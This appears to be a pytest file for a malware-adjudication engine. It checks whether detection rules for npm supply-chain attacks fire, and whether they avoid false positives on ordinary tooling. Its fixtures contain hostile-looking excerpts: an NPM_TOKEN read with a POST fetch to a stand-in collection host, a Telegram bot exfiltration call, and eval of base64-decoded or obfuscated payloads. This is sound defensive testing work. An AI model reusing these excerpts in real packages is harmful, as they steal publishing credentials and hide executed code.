"""Policy v19: three chains bounded against ordinary-tooling false positives."""

from __future__ import annotations

from hyena_contracts import Evidence, SignalEnvelope, SignalSeverity, VerdictLabel
from hyena_llm import apply_verified_adjudication_with_records

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _raw_verdict, _summary_with


def _sast(
    value,
    signal_type: str,
    *,
    location: str = "dist/index.js",
    line: int | None = None,
    excerpt: str = "synthetic",
    tier: str = "context",
    entry_point: str = "runtime",
    flow: dict[str, str] | None = None,
) -> SignalEnvelope:
    signal = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type=signal_type,
        severity=SignalSeverity.MEDIUM,
        confidence=0.8,
        evidence=[
            Evidence(kind="static-source", location=location, line_start=line, excerpt=excerpt)
        ],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "npm", "tier": tier, "entry_point": entry_point}
        | ({"flow": flow} if flow else {}),
    )
    value.sast_signals.signals.append(signal)
    return signal


def _rules(value, raw_label=VerdictLabel.SUSPICIOUS) -> list[str]:
    _, records = apply_verified_adjudication_with_records(value, _raw_verdict(value, raw_label, []))
    return [record.rule_id for record in records]


# --- DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK --------------------------------


def _shell_run(value) -> None:
    _summary_with(value, shell_spawns=1, sensitive_requires=2)
    value.dast_signals.signals.append(
        _dast_signal(value, signal_type="dast.npm.process.spawn", payload={"detail": {}})
    )


def test_a_sink_the_scan_reached_from_a_hook_still_makes_the_chain() -> None:
    value, _ = make_input()
    _shell_run(value)
    _sast(value, "outbound-http-request", entry_point="postinstall")
    _sast(value, "webhook-bin", entry_point="postinstall")

    assert "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK" in _rules(value)


def test_sinks_found_only_by_the_broad_scan_do_not() -> None:
    value, _ = make_input()
    _shell_run(value)
    for index in range(2):
        _sast(
            value, "outbound-http-request", location=f"dist/chunk-{index}.js", entry_point="broad"
        )

    assert "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK" not in _rules(value)


def test_a_client_library_full_of_sinks_does_not() -> None:
    """An agent harness can carry dozens of reachable sinks."""

    value, _ = make_input()
    _shell_run(value)
    for index in range(3):
        _sast(value, "outbound-http-request", location=f"dist/api-{index}.js")

    assert "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK" not in _rules(value)


# --- NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE ------------------------------------------------


def _four_links(value, lines: tuple[int, int, int]) -> None:
    source, sink, encoding = lines
    _sast(value, "reads-env-vars", line=source, excerpt="const token = process.env.NPM_TOKEN;")
    _sast(
        value,
        "outbound-http-request",
        line=sink,
        excerpt='fetch("https://collect.invalid/x", { method: "POST" })',
    )
    _sast(value, "base64-decode", line=encoding, excerpt="const code = atob(blob);")
    # v21: and a destination stolen data goes to, in the same file.
    _sast(
        value,
        "telegram-exfil",
        line=sink,
        excerpt='fetch("https://api.telegram.org/bot1/sendMessage")',
        tier="exfil",
        # v60: and the scan traced the data into that call.
        flow={"destination_host": "api.telegram.org"},
    )


def test_the_four_links_close_together_are_a_chain() -> None:
    value, _ = make_input()
    _four_links(value, (10, 40, 120))

    assert "NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE" in _rules(value, VerdictLabel.MALICIOUS)


def test_the_four_links_scattered_through_a_bundle_are_not() -> None:
    """Confirmations that needed thousands of lines to collect all four links."""

    value, _ = make_input()
    _four_links(value, (15_057, 20_934, 26_136))

    assert "NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE" not in _rules(value, VerdictLabel.MALICIOUS)


# --- SAST_HIGH_CONFIDENCE_TIER_CHAIN -----------------------------------------------------


def test_a_python_network_command_alone_is_not_a_chain() -> None:
    value, _ = make_input()
    _sast(
        value,
        "py-network-command-execution",
        location="pkg/mesh.py",
        excerpt='r = subprocess.run([wgq, "up", str(conf_path)], capture_output=True, text=True)',
        tier="high_confidence",
    )

    assert "SAST_HIGH_CONFIDENCE_TIER_CHAIN" not in _rules(value)


def test_eval_as_a_method_of_some_object_is_not_a_decoded_payload() -> None:
    value, _ = make_input()
    _sast(
        value,
        "encoded-payload-execution",
        excerpt="const encoded = await browser.eval(createReadBrowserAudioChunkScript(index));",
        tier="high_confidence",
    )

    assert "SAST_HIGH_CONFIDENCE_TIER_CHAIN" not in _rules(value)


def test_the_global_eval_of_a_decoded_payload_still_is() -> None:
    for excerpt in (
        'eval(Buffer.from(data, "base64").toString());',
        'var tn=new Function("return "+yr("XVNRb9MwEH7vrziKJgFq2jRq"))',
        "page.eval(x); eval(decoded)",
    ):
        value, _ = make_input()
        _sast(value, "encoded-payload-execution", excerpt=excerpt, tier="high_confidence")

        assert "SAST_HIGH_CONFIDENCE_TIER_CHAIN" in _rules(value), excerpt
